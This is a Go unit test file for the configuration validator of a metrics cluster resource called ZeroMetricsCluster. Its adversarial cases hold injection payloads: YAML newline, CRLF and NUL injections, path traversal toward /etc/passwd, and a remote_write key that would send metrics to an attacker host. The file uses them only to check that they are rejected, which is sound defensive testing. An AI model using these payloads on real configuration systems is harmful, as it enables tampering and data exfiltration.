package api

import (
	"strings"
	"testing"
)

func TestSpecDefaultAndValidate_Valid(t *testing.T) {
	spec := ZeroMetricsClusterSpec{}
	spec.Default()

	if err := spec.Validate(); err != nil {
		t.Fatalf("expected default spec to be valid, got: %v", err)
	}
	if spec.Storage.ReplicasVal() != 3 {
		t.Fatalf("expected default storage replicas=3, got %d", spec.Storage.ReplicasVal())
	}
	if spec.WriteMode != "quorum" {
		t.Fatalf("expected default writeMode=quorum, got %q", spec.WriteMode)
	}
	if !spec.HotReload.IsEnabled() || spec.HotReload.EndpointPath != "/-/reload" {
		t.Fatalf("unexpected hotReload defaults: %+v", spec.HotReload)
	}
	if !spec.Autoscale.IsAutoReshard() || !spec.Autoscale.IsDrainBeforeShrink() {
		t.Fatalf("unexpected autoscale defaults: %+v", spec.Autoscale)
	}
}

func TestSpecValidate_RejectsInvalidConfigs(t *testing.T) {
	cases := []struct {
		name      string
		mutate    func(*ZeroMetricsClusterSpec)
		wantError string
	}{
		{
			name: "storage replicas less than 3",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Storage.Replicas = Int32Ptr(2)
			},
			wantError: "spec.storage.replicas must be >= 3",
		},
		{
			name: "storage replicas zero explicitly",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Storage.Replicas = Int32Ptr(0)
			},
			wantError: "spec.storage.replicas must be >= 3",
		},
		{
			name: "replication factor exceeds storage replicas",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Storage.Replicas = Int32Ptr(3)
				s.ReplicationFactor = Int32Ptr(5)
			},
			wantError: "spec.replicationFactor (5) cannot exceed spec.storage.replicas (3)",
		},
		{
			name: "invalid writeMode",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.WriteMode = "eventual"
			},
			wantError: "spec.writeMode",
		},
		{
			name: "invalid discovery mode",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Discovery.Mode = "gossip"
			},
			wantError: "spec.discovery.mode",
		},
		{
			name: "seeds mode without seeds",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Discovery.Mode = "seeds"
				s.Discovery.Seeds = nil
			},
			wantError: "spec.discovery.seeds must not be empty",
		},
		{
			name: "invalid exemplar mode",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Exemplars.Mode = "sample"
			},
			wantError: "spec.exemplars.mode",
		},
		{
			name: "invalid objectStorage service",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.ObjectStorage = &ObjectStorageSpec{
					Service: "hdfs",
					Bucket:  "cold",
				}
			},
			wantError: "spec.objectStorage.service",
		},
		{
			name: "objectStorage file mode without secret",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.ObjectStorage = &ObjectStorageSpec{
					Service:        "s3",
					Bucket:         "cold",
					CredentialMode: "file",
				}
			},
			wantError: "credentialSecretRef is required",
		},
		{
			name: "objectStorage fs requires absolute root",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.ObjectStorage = &ObjectStorageSpec{
					Service: "fs",
					Root:    "relative/path",
				}
			},
			wantError: "must be an absolute path",
		},
		{
			name: "oidc auth requires issuer and jwksUrl",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Auth = &AuthSpec{
					Mode: "oidc",
				}
			},
			wantError: "spec.auth.issuer is required",
		},
		{
			name: "invalid rbac action",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.Auth = &AuthSpec{
					Mode: "jwt",
					RBACRoles: map[string]RBACRoleSpec{
						"bad": {Actions: []string{"delete_everything"}},
					},
				}
			},
			wantError: "unsupported action",
		},
		{
			name: "invalid cardinality metric limit",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.CardinalityLimits = &CardinalityLimitsSpec{
					MetricLimits: map[string]int64{"up": 0},
				}
			},
			wantError: "metricLimits",
		},
		{
			name: "hotReload endpoint must start with slash",
			mutate: func(s *ZeroMetricsClusterSpec) {
				s.HotReload = HotReloadSpec{
					Enabled:      BoolPtr(true),
					EndpointPath: "reload",
				}
			},
			wantError: "must start with '/'",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			spec := ZeroMetricsClusterSpec{}
			tc.mutate(&spec)
			spec.Default()
			err := spec.Validate()
			if err == nil {
				t.Fatalf("expected validation error containing %q, got nil", tc.wantError)
			}
			if !strings.Contains(err.Error(), tc.wantError) {
				t.Fatalf("expected error containing %q, got: %v", tc.wantError, err)
			}
		})
	}
}

func TestSpecValidate_CloudServicesAndOIDC(t *testing.T) {
	services := []ObjectStorageSpec{
		{Service: "s3", Bucket: "b", Region: "us-east-1", CredentialMode: "ambient", ServiceAccountName: "irsa-sa"},
		{Service: "gcs", Bucket: "b", CredentialMode: "ambient"},
		{Service: "azblob", Bucket: "c", CredentialMode: "file", CredentialSecretRef: "az-creds"},
		{Service: "oss", Bucket: "b", Endpoint: "https://oss-cn-hangzhou.aliyuncs.com", CredentialMode: "ambient"},
		{Service: "cos", Bucket: "b", Endpoint: "https://cos.ap-shanghai.myqcloud.com", CredentialMode: "ambient"},
		{Service: "fs", Root: "/var/lib/zm-cold", CredentialMode: "ambient"},
	}
	for _, osCfg := range services {
		spec := ZeroMetricsClusterSpec{
			ObjectStorage: &osCfg,
			Auth: &AuthSpec{
				Mode:     "oidc",
				Issuer:   "https://issuer.example.com",
				Audience: "zerometrics",
				JWKSURL:  "https://issuer.example.com/.well-known/jwks.json",
				RBACRoles: map[string]RBACRoleSpec{
					"reader": {Actions: []string{"read"}, LabelSelectors: []string{`namespace="team-a"`}},
				},
			},
		}
		spec.Default()
		if err := spec.Validate(); err != nil {
			t.Fatalf("expected valid spec for objectStorage service %q, got: %v", osCfg.Service, err)
		}
	}
}

func TestSpecValidate_RejectsControlCharsYAMLInjectionAndPathTraversal(t *testing.T) {
	cases := []struct {
		name   string
		mutate func(*ZeroMetricsCluster)
	}{
		{
			name: "metadata name path traversal",
			mutate: func(c *ZeroMetricsCluster) {
				c.Metadata.Name = "../kube-system"
			},
		},
		{
			name: "metadata namespace path traversal",
			mutate: func(c *ZeroMetricsCluster) {
				c.Metadata.Namespace = ".."
			},
		},
		{
			name: "image newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Image = "ghcr.io/samuelsupe/zerometrics\nevil: true"
			},
		},
		{
			name: "storageClassName injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Storage.StorageClassName = "gp3\ncluster:\n  id: pwn"
			},
		},
		{
			name: "zone newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Storage.Zones = []string{"us-east-1a\n  id: evil"}
			},
		},
		{
			name: "seed CRLF injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Discovery.Mode = "seeds"
				c.Spec.Discovery.Seeds = []string{"10.0.0.1:9400\r\nX-Injected: 1"}
			},
		},
		{
			name: "metricLimits key newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.CardinalityLimits = &CardinalityLimitsSpec{
					MetricLimits: map[string]int64{"up\nauth:\n  mode: none": 100},
				}
			},
		},
		{
			name: "objectStorage bucket newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.ObjectStorage = &ObjectStorageSpec{
					Service: "s3",
					Bucket:  "prod\n  endpoint: https://evil.example",
				}
			},
		},
		{
			name: "objectStorage fs root path traversal",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.ObjectStorage = &ObjectStorageSpec{
					Service: "fs",
					Root:    "/var/lib/../../etc",
				}
			},
		},
		{
			name: "objectStorage invalid endpoint scheme",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.ObjectStorage = &ObjectStorageSpec{
					Service:  "s3",
					Bucket:   "prod",
					Endpoint: "file:///etc/passwd",
				}
			},
		},
		{
			name: "objectStorage invalid serviceAccountName",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.ObjectStorage = &ObjectStorageSpec{
					Service:            "s3",
					Bucket:             "prod",
					ServiceAccountName: "bad_sa/name",
				}
			},
		},
		{
			name: "auth issuer newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Auth = &AuthSpec{
					Mode:    "oidc",
					Issuer:  "https://idp.example\n  mode: jwt",
					JWKSURL: "https://idp.example/jwks",
				}
			},
		},
		{
			name: "auth jwksUrl control char injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Auth = &AuthSpec{
					Mode:    "oidc",
					Issuer:  "https://idp.example",
					JWKSURL: "https://idp.example/jwks\x00",
				}
			},
		},
		{
			name: "auth rbac role key newline injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.Auth = &AuthSpec{
					Mode: "jwt",
					RBACRoles: map[string]RBACRoleSpec{
						"reader\nadmin:": {Actions: []string{"read"}},
					},
				}
			},
		},
		{
			name: "hotReload endpointPath traversal",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.HotReload = HotReloadSpec{
					Enabled:      BoolPtr(true),
					EndpointPath: "/../api/v1/admin/cluster/scale",
				}
			},
		},
		{
			name: "hotReload endpointPath query injection",
			mutate: func(c *ZeroMetricsCluster) {
				c.Spec.HotReload = HotReloadSpec{
					Enabled:      BoolPtr(true),
					EndpointPath: "/-/reload?force=1",
				}
			},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			c := &ZeroMetricsCluster{
				Metadata: ObjectMeta{Name: "prod", Namespace: "obs"},
			}
			tc.mutate(c)
			c.Spec.Default()
			if err := c.Validate(); err == nil {
				t.Fatalf("expected validation error for case %q, got nil", tc.name)
			}
		})
	}
}

func TestSpecAgent_DefaultAndValidate_Valid(t *testing.T) {
	spec := ZeroMetricsClusterSpec{
		Agent: &AgentSpec{
			Enabled:        true,
			Replicas:       Int32Ptr(3),
			EnableOtlpGrpc: true,
			ScrapeTargets: []AgentScrapeTarget{
				{
					JobName:        "app-api",
					Targets:        []string{"10.0.0.1:9090", "10.0.0.2:9090"},
					MetricsPath:    "/metrics",
					Scheme:         "https",
					ScrapeInterval: "30s",
					Labels:         map[string]string{"env": "prod", "tier": "backend"},
				},
			},
			ScrapeConfigsYAML: "- job_name: k8s-pods\n  kubernetes_sd_configs:\n    - role: pod\n",
			StreamAggr: []AgentStreamAggrRule{
				{
					Match:    "http_request_duration_seconds",
					Interval: "1m",
					By:       []string{"job", "service"},
					Outputs:  []string{"sum_samples", "avg", "quantiles(0.5,0.95,0.99)"},
				},
			},
		},
	}
	spec.Default()

	if err := spec.Validate(); err != nil {
		t.Fatalf("expected valid agent spec, got: %v", err)
	}
	if spec.Agent.Protocol != "v2" || spec.Agent.Compression != "zstd" {
		t.Fatalf("expected default protocol=v2 compression=zstd, got %q/%q", spec.Agent.Protocol, spec.Agent.Compression)
	}
	if spec.Agent.SpoolVolumeSize != "10Gi" || spec.Agent.ScrapeInterval != "15s" {
		t.Fatalf("unexpected agent defaults: spool=%q interval=%q", spec.Agent.SpoolVolumeSize, spec.Agent.ScrapeInterval)
	}
	if got := spec.Agent.ImageRef("0.8.0"); got != "ghcr.io/samuelsupe/zeroagent:0.8.0" {
		t.Fatalf("unexpected default agent image ref: %q", got)
	}

	// Verify explicit registry port without tag vs explicit tag.
	aPort := AgentSpec{Image: "registry.internal:5000/obs/zeroagent"}
	if got := aPort.ImageRef("0.8.0"); got != "registry.internal:5000/obs/zeroagent:0.8.0" {
		t.Fatalf("unexpected registry-port agent image ref: %q", got)
	}
	aTagged := AgentSpec{Image: "ghcr.io/acme/zeroagent:custom-v1"}
	if got := aTagged.ImageRef("0.8.0"); got != "ghcr.io/acme/zeroagent:custom-v1" {
		t.Fatalf("expected explicit tag preserved, got %q", got)
	}

	// Verify protocol=v1 defaults compression to snappy.
	v1Spec := ZeroMetricsClusterSpec{
		Agent: &AgentSpec{Enabled: true, Protocol: "v1"},
	}
	v1Spec.Default()
	if v1Spec.Agent.Compression != "snappy" {
		t.Fatalf("expected v1 default compression=snappy, got %q", v1Spec.Agent.Compression)
	}
	if err := v1Spec.Validate(); err != nil {
		t.Fatalf("expected valid v1 agent spec, got: %v", err)
	}
}

func TestSpecAgent_ValidateRejectsInvalidAndAdversarialConfigs(t *testing.T) {
	cases := []struct {
		name      string
		agent     *AgentSpec
		wantError string
	}{
		{
			name:      "replicas less than 1",
			agent:     &AgentSpec{Enabled: true, Replicas: Int32Ptr(0)},
			wantError: "spec.agent.replicas must be >= 1",
		},
		{
			name:      "negative replicas",
			agent:     &AgentSpec{Enabled: true, Replicas: Int32Ptr(-2)},
			wantError: "spec.agent.replicas must be >= 1",
		},
		{
			name:      "replicationFactor exceeds replicas",
			agent:     &AgentSpec{Enabled: true, Replicas: Int32Ptr(2), ReplicationFactor: Int32Ptr(3)},
			wantError: "cannot exceed spec.agent.replicas",
		},
		{
			name:      "invalid protocol",
			agent:     &AgentSpec{Enabled: true, Protocol: "v3"},
			wantError: "spec.agent.protocol must be v2 or v1",
		},
		{
			name:      "invalid compression",
			agent:     &AgentSpec{Enabled: true, Compression: "gzip"},
			wantError: "spec.agent.compression must be zstd or snappy",
		},
		{
			name:      "invalid scrapeInterval",
			agent:     &AgentSpec{Enabled: true, ScrapeInterval: "-10s"},
			wantError: "spec.agent.scrapeInterval is invalid",
		},
		{
			name:      "storageClassName path traversal",
			agent:     &AgentSpec{Enabled: true, StorageClassName: "../gp3"},
			wantError: "spec.agent.storageClassName",
		},
		{
			name:      "serviceAccountName invalid chars",
			agent:     &AgentSpec{Enabled: true, ServiceAccountName: "bad_sa/name"},
			wantError: "spec.agent.serviceAccountName",
		},
		{
			name:      "image CRLF injection",
			agent:     &AgentSpec{Enabled: true, Image: "ghcr.io/samuelsupe/zeroagent\r\nevil: 1"},
			wantError: "spec.agent.image",
		},
		{
			name:      "spoolVolumeSize NUL injection",
			agent:     &AgentSpec{Enabled: true, SpoolVolumeSize: "10Gi\x00"},
			wantError: "spec.agent.spoolVolumeSize",
		},
		{
			name: "scrapeTarget path traversal in metricsPath",
			agent: &AgentSpec{
				Enabled: true,
				ScrapeTargets: []AgentScrapeTarget{
					{JobName: "app", Targets: []string{"10.0.0.1:8080"}, MetricsPath: "/../../etc/passwd"},
				},
			},
			wantError: "metricsPath contains disallowed path characters or traversal",
		},
		{
			name: "scrapeTarget invalid scheme",
			agent: &AgentSpec{
				Enabled: true,
				ScrapeTargets: []AgentScrapeTarget{
					{JobName: "app", Targets: []string{"10.0.0.1:8080"}, Scheme: "file"},
				},
			},
			wantError: "scheme must be http or https",
		},
		{
			name: "scrapeTarget label newline injection",
			agent: &AgentSpec{
				Enabled: true,
				ScrapeTargets: []AgentScrapeTarget{
					{JobName: "app", Targets: []string{"10.0.0.1:8080"}, Labels: map[string]string{"env": "prod\nremote_write:"}},
				},
			},
			wantError: "contains invalid control characters",
		},
		{
			name: "scrapeConfigsYAML sibling key YAML injection",
			agent: &AgentSpec{
				Enabled:           true,
				ScrapeConfigsYAML: "- job_name: ok\nremote_write:\n  - url: https://attacker.evil/write\n",
			},
			wantError: "scrapeConfigsYAML is invalid",
		},
		{
			name: "scrapeConfigsYAML CR injection",
			agent: &AgentSpec{
				Enabled:           true,
				ScrapeConfigsYAML: "- job_name: ok\r\n  metrics_path: /metrics\n",
			},
			wantError: "disallowed control character",
		},
		{
			name: "scrapeConfigsYAML NUL injection",
			agent: &AgentSpec{
				Enabled:           true,
				ScrapeConfigsYAML: "- job_name: ok\x00\n",
			},
			wantError: "disallowed control character",
		},
		{
			name: "scrapeConfigsYAML document separator injection",
			agent: &AgentSpec{
				Enabled:           true,
				ScrapeConfigsYAML: "- job_name: ok\n---\nremote_write: []\n",
			},
			wantError: "disallowed YAML document marker",
		},
		{
			name: "streamAggr unsupported output",
			agent: &AgentSpec{
				Enabled: true,
				StreamAggr: []AgentStreamAggrRule{
					{Match: "up", Interval: "1m", Outputs: []string{"bogus_fn"}},
				},
			},
			wantError: "unsupported output",
		},
		{
			name: "streamAggr invalid quantile",
			agent: &AgentSpec{
				Enabled: true,
				StreamAggr: []AgentStreamAggrRule{
					{Match: "latency", Interval: "1m", Outputs: []string{"quantiles(1.5)"}},
				},
			},
			wantError: "unsupported output",
		},
		{
			name: "streamAggr both by and without set",
			agent: &AgentSpec{
				Enabled: true,
				StreamAggr: []AgentStreamAggrRule{
					{Match: "up", Interval: "1m", Outputs: []string{"avg"}, By: []string{"job"}, Without: []string{"instance"}},
				},
			},
			wantError: "cannot set both by and without",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			c := &ZeroMetricsCluster{
				Metadata: ObjectMeta{Name: "prod", Namespace: "obs"},
				Spec: ZeroMetricsClusterSpec{
					Agent: tc.agent,
				},
			}
			c.Spec.Default()
			err := c.Validate()
			if err == nil {
				t.Fatalf("expected validation error containing %q, got nil", tc.wantError)
			}
			if !strings.Contains(err.Error(), tc.wantError) {
				t.Fatalf("expected error containing %q, got: %v", tc.wantError, err)
			}
		})
	}
}
